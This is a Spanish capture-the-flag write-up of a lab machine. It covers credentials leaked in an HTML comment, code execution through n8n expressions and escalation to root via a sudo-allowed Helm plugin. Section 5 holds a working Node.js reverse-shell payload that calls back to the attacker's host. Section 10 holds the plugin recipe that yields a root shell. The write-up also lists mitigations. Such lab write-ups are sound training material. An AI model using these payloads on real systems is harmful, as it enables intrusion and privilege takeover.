## Información General

| Campo             | Valor                                                |
| ----------------- | ---------------------------------------------------- |
| Plataforma        | TheHackersLabs                                       |
| Máquina           | Automatismos Rodriguez                               |
| Dificultad        | Facil                                                |
| IP objetivo       | 192.168.241.204                                      |
| Sistema operativo | Ubuntu Linux                                         |
| Servicios         | SSH (22), HTTP nginx 1.28.3 (80), n8n 1.119.0 (5678) |
| Fecha             | 14/12/2026                                           |
| Flags             | user.txt y root.txt                                  |

----
## Resumen del Ataque

La máquina expone una web corporativa de automatismos y, en el puerto 5678, una instancia de n8n. En el código fuente de la web hay una nota de mantenimiento con credenciales temporales del backoffice de n8n. Con ese acceso se ejecuta código mediante un nodo de tipo expresión en un workflow, lo que da una reverse shell como `www-data`. Desde ahí, un fichero legible en la raíz (`/rrhh`) contiene credenciales de usuarios del sistema, y el usuario `pedro` puede ejecutar `helm` como root sin contraseña. Un plugin local de Helm que lanza `/bin/bash` completa la escalada.

---
## Técnicas Usadas

- Escaneo de puertos y de servicios con Nmap
- Revelación de información en código fuente HTML (credenciales en comentario)
- Explotación de n8n 1.119.0 mediante inyección de expresiones (RCE)
- Reverse shell y estabilización de TTY
- Enumeración de SUID y de ficheros sensibles
- Reutilización de credenciales (movimiento lateral a `pedro`)
- Escalada de privilegios mediante `sudo` + plugin local de Helm (GTFOBins-like)

---
## Desarrollo

1. Escaneo de puertos

```
sudo nmap -p- -sS -open --min-rate 5000 -vvv -n -Pn -oN port 192.168.241.204
```

![](images/IMG-20261214175841410.png)

2. Detección de versiones

```
nmap -p 22,80,5678 -sC -sV -oN allport 192.168.241.204
```

![](images/IMG-20261214175841674.png)
![](images/IMG-20261214175841894.png)
![](images/IMG-20261214175842093.png)

El puerto 5678 responde con HTML que contiene metadatos de n8n, así que se identifica como su interfaz web.

3. Revisión del código fuente

```
http://192.168.241.204/
```

![](images/IMG-20261214175842290.png)

En el codigo fuente

```
<!-- Nota mantenimiento TI: Acceso temporal backoffice n8n: admin@automatismosrodriguez.thl / Password123! -->
```

![](images/IMG-20261214175842490.png)

4. Acceso al panel de n8n

```
http://192.168.241.204:5678
```

![](images/IMG-20261214175842660.png)

Se accede con las credenciales encontradas. En **About n8n** aparece la versión:

```
n8n Version 1.119.0
```

![](images/IMG-20261214175842865.png)

La versión 1.119.0 es vulnerable a ejecución remota de código mediante la evaluación de expresiones, el vector que se usa a continuación. Anoto el identificador que figuraba en mis notas, CVE-2025-65964, pero antes de publicar hay que verificarlo, porque el CVE asociado a este fallo de expresiones en n8n que yo recuerdo es otro (CVE-2025-68613).

5. Ejecución de código mediante workflow

Creamos un **workflow**.

![](images/IMG-20261214175843036.png)

Le damos a “**Add first step…**” y añadimos un “**Manual Trigger**”.

![](images/IMG-20261214175843243.png)

Pinchamos en el símbolo de ”**[+]**” y añadimos un “**Edit Fields (Set)**”.

![](images/IMG-20261214175843438.png)

Introducimos la siguiente reverse shell hecha en **nodejs**, nos ponemos en escucha con **Netcat** y pinchamos en “**Execute step**” para que nos ejecute nuestro código.

```
{{ (function(){ return this.process.mainModule.require('child_process').execSync('bash -c "bash -i >& /dev/tcp/192.168.241.130/1234 0>&1"').toString() })() }}
```

![](images/IMG-20261214175843616.png)

```
nc -lvnp 1234 
```

6. Estabilización de la shell

```
script /dev/null -c bash
ctrl+Z
stty raw -echo; fg
reset xterm
export TERM=xterm
export SHELL=bash
stty rows 33 columns 144
```

7. Enumeración inicial como www-data

```
www-data@automatismosrodriguez:~$ grep bash /etc/passwd
```

![](images/IMG-20261214175843807.png)

**Intento fallido:** comprobar sudo directamente.

```
www-data@automatismosrodriguez:~$ sudo -l
```

![](images/IMG-20261214175843990.png)

Buscando binarios SUID, no aparece ninguno explotable de forma directa:

```
www-data@automatismosrodriguez:~$ find / -perm -4000 -type f 2>/dev/null
```

![](images/IMG-20261214175844179.png)

Al revisar la raíz aparece un fichero legible por todos:

```
www-data@automatismosrodriguez:~$ cd /
www-data@automatismosrodriguez:/$ ls -la
```

![](images/IMG-20261214175844346.png)

8. Extracción de credenciales

```
www-data@automatismosrodriguez:/$ strings /rrhh
```

![](images/IMG-20261214175844513.png)

9. Movimiento lateral a pedro

Nos convertimos en el usuario **pedro** con la contraseña **ef5336bb5d0ea71a5c6ca80d9e8473bb**

```
www-data@automatismosrodriguez:/$ su pedro
```

```
pedro@automatismosrodriguez:/$ cd /home/pedro
pedro@automatismosrodriguez:~$ cat user.txt 
```

![](images/IMG-20261214175844670.png)

10. Escalada de privilegios

```
pedro@automatismosrodriguez:~$ sudo -l
```

![](images/IMG-20261214175844853.png)

Helm permite instalar plugins locales. Se crea uno cuyo comando ejecuta una shell:

```
mkdir -p /tmp/pwn
```

```bash
cat > /tmp/pwn/plugin.yaml << 'EOF'
name: pwn
version: "0.1.0"
usage: "pwn"
description: "pwn"
command: "/bin/bash"
EOF
```

![](images/IMG-20261214175845024.png)

```
sudo /usr/bin/helm plugin install /tmp/pwn
```

![](images/IMG-20261214175845190.png)

```
sudo /usr/bin/helm pwn
```

```
root@automatismosrodriguez:/home/pedro# whoami
root
```

![](images/IMG-20261214175845358.png)

```
root@automatismosrodriguez:/home/pedro# cd /root

root@automatismosrodriguez:~# cat root.txt 
```

![](images/IMG-20261214175845533.png)

---
## Lecciones Aprendidas

- Las credenciales en comentarios HTML son una fuga habitual y fácil de detectar. Conviene revisar siempre el código fuente.
- Las interfaces de automatización (n8n, Node-RED, similares) con acceso al editor de nodos equivalen a ejecución de código. Un acceso de backoffice debe tratarse como acceso a la máquina.
- Los ficheros de datos del negocio (como un listado de RRHH) pueden contener credenciales. Hay que revisar `strings` sobre ficheros legibles en rutas inusuales.
- Un `sudo` que permite herramientas con capacidad de ejecutar comandos o cargar plugins (Helm, editores, intérpretes) equivale a root.
- El primer `sudo -l` como `www-data` falló, pero la enumeración de SUID y ficheros legibles dio el camino.

---
## Medidas de Mitigación

- Eliminar credenciales de comentarios HTML y de notas de mantenimiento; gestionar secretos fuera del código servido al cliente.
- Actualizar n8n a una versión parcheada y restringir el acceso al panel (red interna, VPN, SSO con MFA).
- No usar contraseñas por defecto ni temporales sin caducidad, y rotar las credenciales expuestas.
- No almacenar datos personales o credenciales en ficheros legibles por todos (`/rrhh` debería tener permisos 600 y estar fuera de la raíz).
- No dejar hashes de contraseñas en ficheros accesibles; aplicar salting y algoritmos de derivación (bcrypt, argon2).
- Aplicar el principio de mínimo privilegio en `sudoers`: no conceder `helm` ni otras herramientas capaces de ejecutar comandos a usuarios no administradores.

